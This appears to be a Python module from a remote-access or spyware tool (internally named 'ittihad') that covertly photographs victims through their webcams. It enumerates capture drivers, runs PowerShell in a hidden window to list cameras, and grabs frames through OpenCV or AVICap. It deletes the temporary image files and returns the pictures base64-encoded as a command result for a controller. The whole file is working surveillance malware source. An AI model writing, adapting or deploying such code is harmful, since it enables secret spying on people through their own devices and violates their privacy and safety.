import io, os, re, tempfile, ctypes
from core.proto import b64

NAME = "webcam"
_HIDE = 0x08000000
_WM_CAP_DRIVER_CONNECT = 0x040A
_WM_CAP_DRIVER_DISCONNECT = 0x040B
_WM_CAP_GRAB_FRAME = 0x043C
_WM_CAP_FILE_SAVEDIB = 0x0419


def _drivers():
    """Enumerate DirectShow/AVICap capture drivers without opening them."""
    out = []
    try:
        avicap32 = ctypes.windll.avicap32
        for i in range(10):
            name = ctypes.create_unicode_buffer(128)
            ver = ctypes.create_unicode_buffer(128)
            ok = avicap32.capGetDriverDescriptionW(i, name, 128, ver, 128)
            if ok and name.value.strip():
                out.append((i, name.value.strip()))
            elif i > 0 and not ok:
                break
    except Exception:
        pass
    return out


def _pnp_names():
    try:
        import subprocess
        p = subprocess.run(
            ["powershell", "-NoP", "-Command",
             "Get-PnpDevice -Class Camera,Image -Status OK -ErrorAction SilentlyContinue | "
             "Select-Object -ExpandProperty FriendlyName"],
            capture_output=True, timeout=15, creationflags=_HIDE)
        return [ln.strip() for ln in p.stdout.decode("utf-8", "replace").splitlines() if ln.strip()]
    except Exception:
        return []


def _cap_cv2(index):
    try:
        import cv2
    except Exception:
        return None
    try:
        cap = cv2.VideoCapture(index, cv2.CAP_DSHOW)
        if not cap.isOpened():
            cap.release()
            return None
        frame = None
        for _ in range(10):
            ok, frame = cap.read()
            if ok and frame is not None:
                break
        cap.release()
        if frame is None:
            return None
        ok, enc = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 82])
        if ok:
            return "jpg", enc.tobytes()
    except Exception:
        pass
    return None


def _cap_avicap(index):
    tmp = os.path.join(tempfile.gettempdir(), f"ittihad_cam_{os.getpid()}_{index}.bmp")
    try:
        avicap32 = ctypes.windll.avicap32
        user32 = ctypes.windll.user32
        user32.SendMessageW.argtypes = [ctypes.c_void_p, ctypes.c_uint, ctypes.c_size_t, ctypes.c_void_p]
        user32.SendMessageW.restype = ctypes.c_ssize_t
        avicap32.capCreateCaptureWindowW.argtypes = [ctypes.c_wchar_p, ctypes.c_uint32, ctypes.c_int, ctypes.c_int,
                                                     ctypes.c_int, ctypes.c_int, ctypes.c_void_p, ctypes.c_uint]
        avicap32.capCreateCaptureWindowW.restype = ctypes.c_void_p
        hwnd = avicap32.capCreateCaptureWindowW("ittihad", 0, 0, 0, 320, 240, None, 0)
        if not hwnd:
            return None
        ok = False
        try:
            if user32.SendMessageW(hwnd, _WM_CAP_DRIVER_CONNECT, index, 0):
                user32.SendMessageW(hwnd, _WM_CAP_GRAB_FRAME, 0, 0)
                buf = ctypes.create_unicode_buffer(tmp)
                ok = bool(user32.SendMessageW(hwnd, _WM_CAP_FILE_SAVEDIB, 0, ctypes.cast(buf, ctypes.c_void_p)))
                user32.SendMessageW(hwnd, _WM_CAP_DRIVER_DISCONNECT, 0, 0)
        finally:
            user32.DestroyWindow(hwnd)
        if ok and os.path.isfile(tmp) and os.path.getsize(tmp) > 128:
            with open(tmp, "rb") as f:
                raw = f.read()
            return "bmp", raw
    except Exception:
        pass
    finally:
        try:
            os.remove(tmp)
        except OSError:
            pass
    return None


def _capture(index):
    got = _cap_cv2(index)
    if got:
        return got
    return _cap_avicap(index)


def snap(args=None):
    drivers = _drivers()
    if args:
        try:
            indexes = [int(args[0])]
        except Exception:
            indexes = [i for i, _ in drivers] or list(range(4))
    else:
        indexes = [i for i, _ in drivers] or list(range(4))
    items = []
    for idx in indexes:
        got = _capture(idx)
        if not got:
            continue
        fmt, raw = got
        items.append({"name": f"cam{idx}.{fmt}", "format": fmt, "size": len(raw), "data": b64(raw)})
    if not items:
        return {"ok": False, "error": "no camera or capture failed"}
    return {"ok": True, "items": items, "count": len(items)}


COMMANDS = {"webcam": snap}
